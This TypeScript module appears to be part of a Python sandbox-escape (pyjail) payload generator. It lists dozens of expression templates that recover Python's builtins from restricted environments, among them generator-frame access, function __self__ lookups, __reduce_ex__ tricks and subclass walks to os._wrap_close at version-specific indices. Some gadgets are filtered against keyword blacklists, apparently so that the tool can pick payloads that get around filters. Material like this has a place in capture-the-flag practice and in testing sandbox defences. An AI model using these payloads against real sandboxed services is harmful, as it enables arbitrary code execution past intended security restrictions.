import type { Gadget } from '../types';

/**
 * Helper to create a standard subclass walk gadget.
 * Pattern: {base}.__subclasses__()[INDEX].__init__.__globals__['__builtins__']
 */
function makeSubclassWalkGadget(
  index: number,
  priority: number,
  minPython?: string,
  maxPython?: string,
  description?: string,
): Gadget {
  return {
    id: `builtins_subclass_${index}`,
    description: description ?? `subclass walk to index ${index}`,
    produces: 'builtins',
    requires: { base: 'class_obj' },
    template:
      `{base}.__subclasses__()[${index}].__init__.__globals__['__builtins__']`,
    priority,
    minPython,
    maxPython,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  };
}

// ---------------------------------------------------------------------------
// Consolidated subclass walk variants — key indices across Python 3.9-3.13
// ---------------------------------------------------------------------------
// Common target classes by index range (CPython 3.x):
//   61-80   warnings.catch_warnings
//   96-120  FileLoader / IncrementalDecoder
//   127-170 os._wrap_close (most common pyjail target)
//   180-240 _sitebuiltins._Helper / _Printer
const subclassWalkVariants: Gadget[] = [
  // warnings.catch_warnings range — reduced to 2 key indices
  makeSubclassWalkGadget(61, 4, undefined, undefined,
    'subclass walk via warnings.catch_warnings at index 61'),
  makeSubclassWalkGadget(80, 4, undefined, undefined,
    'subclass walk via warnings.catch_warnings at index 80'),

  // Mid-range (FileLoader, IncrementalDecoder)
  makeSubclassWalkGadget(96, 4),
  makeSubclassWalkGadget(118, 4, undefined, undefined,
    'subclass walk via FileLoader.get_data at index 118'),

  // os._wrap_close range (primary jailbreak target) — 4 key indices
  makeSubclassWalkGadget(133, 3,
    undefined, undefined,
    'subclass walk to os._wrap_close at index 133 (Python 3.9-3.12)'),
  makeSubclassWalkGadget(142, 3,
    undefined, undefined,
    'subclass walk to os._wrap_close at index 142 (Python 3.9-3.13)'),
  makeSubclassWalkGadget(158, 3, '3.10', undefined,
    'subclass walk to os._wrap_close at index 158 (Python 3.11)'),
  makeSubclassWalkGadget(160, 3, '3.11', undefined),

  // _sitebuiltins range
  makeSubclassWalkGadget(180, 4, undefined, undefined,
    'subclass walk via _sitebuiltins._Helper at index 180'),
  makeSubclassWalkGadget(200, 4,
    undefined, undefined,
    'subclass walk at index 200 (_sitebuiltins range)'),
];

// ---------------------------------------------------------------------------
// All builtins gadgets
// ---------------------------------------------------------------------------
export const builtinsGadgets: Gadget[] = [
  // === Self-contained (no dependencies) — highest priority ===
  {
    id: 'builtins_gen_frame',
    description: '(a for a in ()).gi_frame.f_builtins — generator frame builtins',
    produces: 'builtins',
    requires: {},
    template: '(a for a in ()).gi_frame.f_builtins',
    priority: 0,
  },
  {
    id: 'builtins_id_self',
    description: 'id.__self__.__dict__ — builtins dict via id function',
    produces: 'builtins',
    requires: {},
    template: 'id.__self__.__dict__',
    priority: 0,
  },
  {
    id: 'builtins_print_self',
    description: 'print.__self__.__dict__ — builtins dict via print function',
    produces: 'builtins',
    requires: {},
    template: 'print.__self__.__dict__',
    priority: 1,
  },
  {
    id: 'builtins_open_self',
    description: 'open.__self__.__dict__ — builtins dict via open function',
    produces: 'builtins',
    requires: {},
    template: 'open.__self__.__dict__',
    priority: 2,
  },
  {
    id: 'builtins_len_self',
    description: 'len.__self__.__dict__ — builtins dict via len function',
    produces: 'builtins',
    requires: {},
    template: 'len.__self__.__dict__',
    priority: 2,
  },
  {
    id: 'builtins_eval_self',
    description: 'eval.__self__.__dict__ — builtins dict via eval function',
    produces: 'builtins',
    requires: {},
    template: 'eval.__self__.__dict__',
    priority: 2,
  },
  {
    id: 'builtins_getattr_self',
    description: 'getattr.__self__.__dict__ — builtins dict via getattr function',
    produces: 'builtins',
    requires: {},
    template: 'getattr.__self__.__dict__',
    priority: 3,
  },
  {
    id: 'builtins_ord_self',
    description: 'ord.__self__.__dict__ — builtins dict via ord function',
    produces: 'builtins',
    requires: {},
    template: 'ord.__self__.__dict__',
    priority: 3,
  },
  {
    id: 'builtins_chr_self',
    description: 'chr.__self__.__dict__ — builtins dict via chr function',
    produces: 'builtins',
    requires: {},
    template: 'chr.__self__.__dict__',
    priority: 3,
  },
  {
    id: 'builtins_repr_self',
    description: 'repr.__self__.__dict__ — builtins dict via repr function',
    produces: 'builtins',
    requires: {},
    template: 'repr.__self__.__dict__',
    priority: 3,
  },
  {
    id: 'builtins_max_self',
    description: 'max.__self__.__dict__ — builtins dict via max function',
    produces: 'builtins',
    requires: {},
    template: 'max.__self__.__dict__',
    priority: 3,
  },
  {
    id: 'builtins_gen_frame_back',
    description:
      '(a for a in ()).gi_frame.f_back.f_builtins — generator frame back reference',
    produces: 'builtins',
    requires: {},
    template: '(a for a in ()).gi_frame.f_back.f_builtins',
    priority: 4,
  },
  {
    id: 'builtins_gen_async_frame',
    description: '(await _ for _ in ()).ag_frame.f_builtins — async generator frame builtins',
    produces: 'builtins',
    requires: {},
    template: '(await _ for _ in ()).ag_frame.f_builtins',
    priority: 3,
    minPython: '3.9',
  },
  {
    id: 'builtins_reduce_ex',
    description:
      '().__reduce_ex__(2)[0].__builtins__ — builtins via tuple reduce_ex',
    produces: 'builtins',
    requires: {},
    template: '().__reduce_ex__(2)[0].__builtins__',
    priority: 3,
  },
  {
    id: 'builtins_reduce_ex_globals',
    description:
      '().__reduce_ex__(2)[0].__init__.__globals__[\'__builtins__\']'
      + ' — builtins via reduce_ex init globals',
    produces: 'builtins',
    requires: {},
    template: '().__reduce_ex__(2)[0].__init__.__globals__[\'__builtins__\']',
    priority: 4,
  },
  {
    id: 'builtins_type_self',
    description: 'type.__self__.__dict__ — builtins dict via type function',
    produces: 'builtins',
    requires: {},
    template: 'type.__self__.__dict__',
    priority: 4,
  },
  {
    id: 'builtins_abs_self',
    description: 'abs.__self__.__dict__ — builtins dict via abs function',
    produces: 'builtins',
    requires: {},
    template: 'abs.__self__.__dict__',
    priority: 4,
  },
  {
    id: 'builtins_help_class',
    description: 'help.__class__.__init__.__globals__[\'__builtins__\'] — builtins via _sitebuiltins._Helper class',
    produces: 'builtins',
    requires: {},
    template: "help.__class__.__init__.__globals__['__builtins__']",
    priority: 5,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'builtins_exc_traceback',
    description: '().__class__.__mro__[1].__subclasses__()[-1].__init__.__globals__[\'__builtins__\'] — builtins via last subclass of object (exception-adjacent)',
    produces: 'builtins',
    requires: {},
    template: "().__class__.__mro__[1].__subclasses__()[-1].__init__.__globals__['__builtins__']",
    priority: 6,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },

  // === Subclass walk (requires class_obj) ===
  ...subclassWalkVariants,

  // === type.__subclasses__ (requires type_obj) ===
  {
    id: 'builtins_type_subclasses',
    description:
      '{type}.__subclasses__({type})[0].register.__globals__[\'__builtins__\']'
      + ' — type subclass walk via register',
    produces: 'builtins',
    requires: { type: 'type_obj' },
    template:
      "{type}.__subclasses__({type})[0].register.__globals__['__builtins__']",
    priority: 5,
  },
  {
    id: 'builtins_type_subclasses_init',
    description:
      '{type}.__subclasses__({type})[0].__init__.__globals__[\'__builtins__\']'
      + ' — type subclass walk via __init__',
    produces: 'builtins',
    requires: { type: 'type_obj' },
    template:
      "{type}.__subclasses__({type})[0].__init__.__globals__['__builtins__']",
    priority: 6,
  },
  {
    id: 'builtins_type_subclasses_last',
    description:
      '{type}.__subclasses__({type})[-1].__init__.__globals__[\'__builtins__\']'
      + ' — type subclass walk via last subclass __init__',
    produces: 'builtins',
    requires: { type: 'type_obj' },
    template:
      "{type}.__subclasses__({type})[-1].__init__.__globals__['__builtins__']",
    priority: 6,
  },
  {
    id: 'builtins_type_subclasses_second',
    description:
      '{type}.__subclasses__({type})[1].__init__.__globals__[\'__builtins__\']'
      + ' — type subclass walk via second subclass __init__',
    produces: 'builtins',
    requires: { type: 'type_obj' },
    template:
      "{type}.__subclasses__({type})[1].__init__.__globals__['__builtins__']",
    priority: 7,
  },
  {
    id: 'builtins_type_subclasses_third',
    description:
      '{type}.__subclasses__({type})[2].__init__.__globals__[\'__builtins__\']'
      + ' — type subclass walk via third subclass __init__',
    produces: 'builtins',
    requires: { type: 'type_obj' },
    template:
      "{type}.__subclasses__({type})[2].__init__.__globals__['__builtins__']",
    priority: 7,
  },

];
